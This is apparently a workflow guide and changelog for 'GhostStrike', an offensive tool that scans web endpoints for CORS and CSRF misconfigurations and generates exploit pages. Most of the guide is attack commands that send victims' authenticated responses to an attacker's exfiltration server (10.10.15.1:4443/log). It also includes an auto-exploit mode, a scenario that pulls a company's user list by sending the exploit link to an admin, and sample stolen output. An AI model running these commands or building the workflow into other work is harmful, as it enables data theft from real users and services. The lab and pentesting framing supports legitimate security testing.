═══════════════════════════════════════════════════════════════
          GHOSTSTRIKE - SCAN → IDENTIFY → CHOOSE
                 Enhanced Workflow Guide
═══════════════════════════════════════════════════════════════

🎯 NEW WORKFLOW: Scan shows vulnerabilities + available attacks!

═══════════════════════════════════════════════════════════════

📊 THE PROCESS

Step 1: SCAN
  ghoststrike --scan -u https://target.com/api -v

Step 2: REVIEW FINDINGS
  Tool shows:
    ✓ Vulnerabilities found
    ✓ Severity levels
    ✓ Available attacks for EACH vulnerability
    ✓ Recommended commands

Step 3: CHOOSE ATTACK
  Based on scan results:
    --generate cors-exfil    (Arbitrary Origin)
    --generate cors-null     (Null Origin)
    --generate cors-wildcard (Wildcard)
    --generate csrf-get      (CSRF)
    --generate csrf-post     (CSRF)

═══════════════════════════════════════════════════════════════

📋 EXAMPLE OUTPUT

$ ghoststrike --scan -u https://cors-misconfigs.htb/profile.php -v

============================================================
CORS VULNERABILITY SCAN
============================================================

[*] Target: https://cors-misconfigs.htb/profile.php

[*] Testing arbitrary origin reflection...
[!] VULNERABLE: Arbitrary Origin Reflection

[*] Testing null origin trust...
[!] VULNERABLE: Null Origin Trust

============================================================
SCAN RESULTS
============================================================

[!] Found 2 vulnerability(ies):

[1] Arbitrary Origin Reflection
    Severity: High
    Credentials: True
    Test Origin: https://evil.com
    Details: Origin is reflected in CORS headers
    
    Available Attacks:
      → CORS Arbitrary Origin (cors-exfil)
      → Full data exfiltration with credentials
      → CSRF token bypass via CORS

[2] Null Origin Trust
    Severity: High
    Credentials: True
    Test Origin: null
    Details: Origin null is explicitly trusted
    
    Available Attacks:
      → CORS Null Origin (cors-null)
      → Sandboxed iframe exploitation
      → Credential-based data theft

============================================================
EXPLOITATION OPTIONS
============================================================

Option 1: Auto-exploit (recommended)
  ghoststrike --scan -u https://cors-misconfigs.htb/profile.php \
    --auto-exploit -e <exfil-url> \
    --server --ssl --port 4443

Option 2: Choose specific attack
  # Arbitrary Origin Reflection
  ghoststrike --generate cors-exfil \
    -t https://cors-misconfigs.htb/profile.php \
    -e <exfil-url> \
    --server --ssl --port 4443

  # Null Origin Trust
  ghoststrike --generate cors-null \
    -t https://cors-misconfigs.htb/profile.php \
    -e <exfil-url> \
    --server --ssl --port 4443

═══════════════════════════════════════════════════════════════

🎯 VULNERABILITY → ATTACK MAPPING

Scan Found                     →  Choose This Attack
────────────────────────────────────────────────────────────
Arbitrary Origin Reflection    →  --generate cors-exfil
 - Any origin trusted
 - Credentials allowed

Null Origin Trust             →  --generate cors-null
 - Origin: null trusted
 - Uses sandboxed iframe

Wildcard Origin               →  --generate cors-wildcard
 - Access-Control-Allow-Origin: *
 - No credentials needed

Improper Whitelist            →  --generate cors-exfil
 - Postfix/prefix matching
 - Requires matching domain

CSRF (No token)               →  --generate csrf-get/post
 - No CSRF protection
 - Parameter manipulation

CSRF Token Bypass             →  --generate csrf-bypass
 - CORS + CSRF vulnerability
 - Token extraction possible

═══════════════════════════════════════════════════════════════

⚡ QUICK COMMANDS

After scanning, choose:

# Arbitrary Origin
ghoststrike --generate cors-exfil \
  -t <target-from-scan> \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443

# Null Origin
ghoststrike --generate cors-null \
  -t <target-from-scan> \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443

# Wildcard (Internal)
ghoststrike --generate cors-wildcard \
  -t http://192.168.1.50/api \
  -e https://10.10.15.1:4443/log \
  --server --ssl --port 4443

# With Element Extraction
ghoststrike --generate cors-exfil \
  -t <target> \
  -e <exfil> \
  --element-id userData \
  --server --ssl --port 4443

═══════════════════════════════════════════════════════════════

🔧 FIXED: BASE64 DECODING ISSUE

Your Issue:
  [-] Failed to decode: Invalid base64-encoded string: 
      number of data characters (18549) cannot be 1 more 
      than a multiple of 4

Fixed! Now:
  ✓ Automatic base64 padding correction
  ✓ Shows first 500 chars (not entire huge response)
  ✓ Saves full data to ghoststrike_exfil.txt
  ✓ Falls back to raw save if decode fails

Output Now:
  [+] EXFILTRATED DATA:
  <html>
  <head>...</head>
  ... (18549 total characters)
  
  [*] Full data saved to: ghoststrike_exfil.txt

═══════════════════════════════════════════════════════════════

📊 WORKFLOW OPTIONS

Option A: Scan → Auto-Exploit (Fastest)
  ghoststrike --scan -u <target> \
    --auto-exploit -e <exfil> \
    --server --ssl --port 4443
  
  ✓ Tool picks best attack automatically
  ✓ One command
  ✓ Fastest

Option B: Scan → Choose Attack (Control)
  # Step 1: Scan
  ghoststrike --scan -u <target> -v
  
  # Step 2: Review available attacks
  
  # Step 3: Choose specific attack
  ghoststrike --generate <attack-type> \
    -t <target> -e <exfil> \
    --server --ssl --port 4443
  
  ✓ Full control over attack type
  ✓ Can try multiple attacks
  ✓ Good for testing

Option C: Scan → Save → Review → Exploit
  # Scan and save
  ghoststrike --scan -u <target> -v > scan.txt
  
  # Review at leisure
  cat scan.txt
  
  # Generate when ready
  ghoststrike --generate <attack-type> \
    -t <target> -e <exfil> -o exploit.html
  
  ✓ Good for documentation
  ✓ Can review findings
  ✓ Multiple team members can review

═══════════════════════════════════════════════════════════════

🎓 REAL-WORLD EXAMPLE

Scenario: Pentesting Company API

# Step 1: Scan
$ ghoststrike --scan -u https://api.company.com/v1/users \
    -H "Authorization: Bearer token" -v

Results:
  [!] Found: Arbitrary Origin Reflection (High)
      Available Attacks:
        → CORS Arbitrary Origin (cors-exfil)
        → Full data exfiltration with credentials

# Step 2: Choose Attack (based on scan results)
$ ghoststrike --generate cors-exfil \
    -t https://api.company.com/v1/users \
    -e https://10.10.15.1:4443/log \
    --element-id userList \
    --server --ssl --port 4443

# Step 3: Deliver
Send: https://10.10.15.1:4443/exploit to admin

# Step 4: Monitor
[+] EXFILTRATED DATA:
<ul id="userList">
  <li>admin@company.com</li>
  <li>user1@company.com</li>
  ...
</ul>

[*] Full data saved to: ghoststrike_exfil.txt

Success! User list exfiltrated.

═══════════════════════════════════════════════════════════════

💡 PRO TIPS

1. Always scan with -v (verbose) first
2. Review "Available Attacks" section carefully
3. Copy recommended commands from scan output
4. Use --element-id for large responses
5. Check ghoststrike_exfil.txt for full data
6. Use --auto-exploit for speed, --generate for control
7. Document scan results for reporting
8. Test locally with two browsers first

═══════════════════════════════════════════════════════════════

🐛 TROUBLESHOOTING

"No vulnerabilities found"
  → Add authentication: -c "session=xxx"
  → Try different endpoint
  → Use -v for details

"Base64 decode error"
  → Fixed in this version!
  → Check ghoststrike_exfil.txt for data
  → Check ghoststrike_exfil_raw.txt if still failing

"Which attack should I use?"
  → Look at "Available Attacks" in scan output
  → Use recommended command
  → Or use --auto-exploit

═══════════════════════════════════════════════════════════════

📋 COMMAND CHEAT SHEET

Scan:
  ghoststrike --scan -u <target> -v

After Scan - Choose:
  --generate cors-exfil     # Arbitrary origin
  --generate cors-null      # Null origin
  --generate cors-wildcard  # Wildcard
  --generate csrf-get       # CSRF GET
  --generate csrf-post      # CSRF POST
  --generate csrf-bypass    # CSRF + CORS

Common Flags:
  -t <target>              # Target URL
  -e <exfil>               # Exfil URL
  --element-id <id>        # Extract specific element
  --server --ssl --port    # Start HTTPS server
  -o <file>                # Save to file

═══════════════════════════════════════════════════════════════

🎯 DECISION TREE

Q: Do you know what vulnerability exists?
├─ NO
│  └─→ Scan first: ghoststrike --scan -u <target> -v
│      └─→ Review "Available Attacks"
│          └─→ Choose specific --generate command
│
└─ YES
   └─→ Use --generate directly
       └─→ ghoststrike --generate <type> -t <target> -e <exfil>

Q: Want fastest exploitation?
└─ YES
   └─→ Use --auto-exploit
       └─→ ghoststrike --scan -u <target> \
             --auto-exploit -e <exfil> \
             --server --ssl --port 4443

═══════════════════════════════════════════════════════════════

🎉 WHAT'S NEW

1. ✅ Scan shows "Available Attacks" for each vulnerability
2. ✅ Recommended commands in scan output
3. ✅ --generate cors-null support
4. ✅ --generate cors-wildcard support
5. ✅ Fixed base64 decoding errors
6. ✅ Better output truncation (first 500 chars)
7. ✅ Full data always saved to file
8. ✅ Fallback to raw data if decode fails

═══════════════════════════════════════════════════════════════

🚀 SUMMARY

Old Way:
  $ ghoststrike --scan -u <target>
  [!] Found: Arbitrary Origin Reflection
  
  $ # Now what? Which command do I use?
  $ # Have to remember or look it up

New Way:
  $ ghoststrike --scan -u <target> -v
  [!] Found: Arbitrary Origin Reflection
  
  Available Attacks:
    → CORS Arbitrary Origin (cors-exfil)
  
  Recommended:
    ghoststrike --generate cors-exfil \
      -t <target> -e <exfil> \
      --server --ssl --port 4443
  
  $ # Perfect! Copy and paste!

═══════════════════════════════════════════════════════════════

Ghost Ops Security - GhostStrike v1.0.0
Scan → Identify → Choose → Exploit

Now you know exactly which attack to use! 🎯